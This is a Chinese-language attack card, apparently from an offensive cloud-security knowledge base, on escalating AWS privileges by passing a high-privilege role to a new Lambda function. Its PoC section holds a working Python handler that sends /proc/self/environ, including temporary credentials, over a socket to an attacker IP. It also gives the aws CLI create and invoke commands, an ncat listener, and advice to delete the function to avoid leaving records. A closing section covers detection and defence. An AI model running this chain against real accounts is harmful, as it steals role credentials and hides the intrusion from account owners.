---
id: cloud-cloud-iam-lambda-passrole-createfunction-env-credential
title: iam:PassRole + lambda:CreateFunction 提权：创建绑定高权限角色的函数并触发，读 /proc/self/environ 窃取执行角色临时凭证
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: lambda-passrole-createfunction-env-credential-privesc
tags:
- cloud
- aws
- iam
- lambda
- privilege-escalation
- passrole
- credential
- serverless
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1058
  verified_at: '2026-12-11T02:51:32+08:00'
  notes: 已对照原文与5张图核对：list-roles选Test角色、create-function绑定角色、invoke后ncat收/proc/self/environ含临时凭证均一致；top dedup候选为应用漏洞读长期AK链，非同一链；无来源泄漏
url: /docs/cloud/cloud-iam/cloud-cloud-iam-lambda-passrole-createfunction-env-credential/
draft: false
kb_aliases:
- Lambda PassRole 提权
- CreateFunction 提权
- lambda:CreateFunction
- iam:PassRole Lambda
- Lambda 环境变量窃取凭证
- /proc/self/environ 读 AWS 凭证
- 匿名函数提权
---

## 一句话结论

拥有 `iam:PassRole` 且能把角色传给 Lambda（`lambda:CreateFunction`，通常连带 `lambda:InvokeFunction`）时，攻击者创建一个绑定高权限角色（如管理员角色）的函数，函数代码在运行时读取 `/proc/self/environ` 并把内容外带，即可拿到该执行角色的临时凭证 `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN`，用这组凭证调用 AWS API 完成从低权限到角色权限的提权。

## 原理

- **PassRole 是“传递”不是“拥有”**：`iam:PassRole` 只允许把一个 IAM 角色交给 AWS 服务（这里是 Lambda）使用；用户自己并不会获得角色权限，但服务以该角色身份运行代码时，角色权限就作用在攻击者可控的代码上——这是提权的关键错位。
- **创建即可执行**：`lambda:CreateFunction` 允许定义函数代码与执行角色；函数创建后由 `lambda:InvokeFunction`（或函数 URL 等触发方式）执行，攻击者控制代码即控制执行内容。若策略把 `CreateFunction` 与 `InvokeFunction` 一起授予，整条链闭合。
- **角色凭证就在环境里**：Lambda 运行时会把执行角色的临时安全凭证以环境变量 `AWS_ACCESS_KEY_ID`、`AWS_SECRET_ACCESS_KEY`、`AWS_SESSION_TOKEN` 注入函数进程（另有 `AWS_REGION`、`AWS_LAMBDA_FUNCTION_NAME`、`AWS_LAMBDA_LOG_GROUP_NAME` 等）。函数内任意代码执行都能读到这些值，凭证有效期即角色会话时长。
- **为什么读 `/proc/self/environ`**：函数内直接 `os.environ` 即可读环境变量；原文用 `/proc/self/environ`（Linux 进程环境块的镜像，NUL 分隔）同样有效，且不依赖语言运行时封装。读出后通过 socket/HTTP 外带即可。
- **权限面取决于角色**：拿到的是被 PassRole 传递的那个角色的临时凭证，若该角色是管理员或具备高权限（S3/EC2/IAM/Secrets Manager 等），提权结果即等同该角色；`aws sts get-caller-identity` 可确认身份为 `assumed-role/<role>/<function>`。

## 触发条件

- 当前 IAM 身份具备 `iam:PassRole`，且 `iam:PassedToService` 条件允许传给 `lambda.amazonaws.com`（或无该条件）。
- 同时具备 `lambda:CreateFunction`（以及执行所需的 `lambda:InvokeFunction` 或等价触发权限）。
- 存在可被传递的高权限角色，且该角色的信任策略允许 `lambda.amazonaws.com` `sts:AssumeRole`。
- Lambda 能出网到攻击者监听地址（读 `/proc/self/environ` 后外带）。
- 未被 permissions boundary、SCP 或 `iam:PassRole` 的资源/服务条件限制。

## 利用步骤

1. **确认权限与目标角色**：`aws iam list-roles` 找信任 `lambda.amazonaws.com` 且权限高的角色（原文用 `Test` 角色演示）；确认当前身份有 PassRole 与 CreateFunction。
2. **准备代码包**：编写读取 `/proc/self/environ` 并通过 socket 发送的 Python 代码，压缩为 zip（入口文件与 `--handler` 对应，如 `rev.py` + `rev.lambda_handler`；文件名不匹配会报错）。
3. **创建函数并绑定角色**：
   `aws lambda create-function --function-name <name> --runtime python3.9 --role arn:aws:iam::<acct>:role/<target-role> --handler rev.lambda_handler --zip-file fileb://rev.zip`
4. **触发函数**：`aws lambda invoke --function-name <name> out.txt`；攻击者端 `ncat -lvp <port>` 收到函数环境变量，其中含执行角色的临时凭证。
5. **使用凭证**：把 AK/SK/SESSION_TOKEN 配置为本地凭证（临时凭证必须同时设置 session token），`aws sts get-caller-identity` 确认身份，再按角色权限操作资源。
6. **清理**：按授权范围删除函数与日志（`aws lambda delete-function`），避免留下创建记录。

## PoC

```python
# rev.py：读取 /proc/self/environ 外带到攻击者监听端口
import socket

def lambda_handler(event, context):
    with open('/proc/self/environ', 'r') as f:
        content = f.read()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(('<attacker-ip>', 2333))
    s.sendall(content.encode())
    s.close()
    return 0
```

```bash
# 创建绑定高权限角色的函数并触发
zip rev.zip rev.py
aws lambda create-function --function-name lambda-user-rev --runtime python3.9 \
  --role arn:aws:iam::<acct>:role/Test --handler rev.lambda_handler \
  --zip-file fileb://rev.zip
aws lambda invoke --function-name lambda-user-rev out.txt
```

```bash
# 攻击者监听端（原文实测收到含 AWS_ACCESS_KEY_ID/AWS_SECRET_ACCESS_KEY/AWS_SESSION_TOKEN 的环境变量）
ncat -lvp 2333
```

说明：原文在测试账号中完整复现——创建函数、触发、ncat 收到 `/proc/self/environ` 内容（含区域、函数名与临时凭证），并可用该凭证继续调用 API。反向 shell 在 Lambda 中会秒断，直接读环境变量外带更可靠。

## 变体与关联

- **凭证使用**：拿到的临时凭证如何用（EC2/SSM/Secrets Manager）见 [[cloud-cloud-iam-lambda-runtime-temp-credential-ec2-ssm]]；本卡侧重“如何通过 PassRole+CreateFunction 拿到该凭证”。
- **既有函数篡改**：不具备 CreateFunction 但有 `lambda:UpdateFunctionCode` 时，可直接替换既有高权限函数的代码，见 [[cloud-cloud-iam-lambda-updatefunctioncode-invoke-credential]]。
- **配置注入**：有 `lambda:UpdateFunctionConfiguration` 时可通过环境变量注入或改绑角色，见 [[cloud-cloud-iam-lambda-updatefunctionconfiguration-env-injection]]。
- **通用 PassRole 面**：PassRole 还可传给 EC2、Glue、CloudFormation、SageMaker 等服务，见 [[cloud-cloud-iam-aws-dangerous-permission-privesc]]。
- **边界**：`iam:PassedToService` 条件限制服务、permissions boundary 限制函数角色权限、SCP 禁止相关动作、目标角色信任策略不含 `lambda.amazonaws.com`、Lambda 无出网时链失败。

## 检测与防御

- **CloudTrail**：监控 `CreateFunction`（尤其带高权限 `role` 参数）、`Invoke` 与随后的 `GetCallerIdentity`/敏感 API 序列；关注创建后立刻调用、函数代码含 `environ`/socket 外带特征的行为。
- **策略**：`iam:PassRole` 加 `iam:PassedToService` 条件并限定可传递的角色 ARN；不要给普通身份同时授予 PassRole 与 CreateFunction/InvokeFunction；用 permissions boundary 与 SCP 限制 Lambda 角色权限。
- **网络**：限制 Lambda 出网（无 NAT、出站白名单、VPC 端点），阻断向任意外部地址外带凭证。
- **响应**：删除恶意函数、轮换被窃角色凭证、审查角色信任策略与近期 IAM 变更。
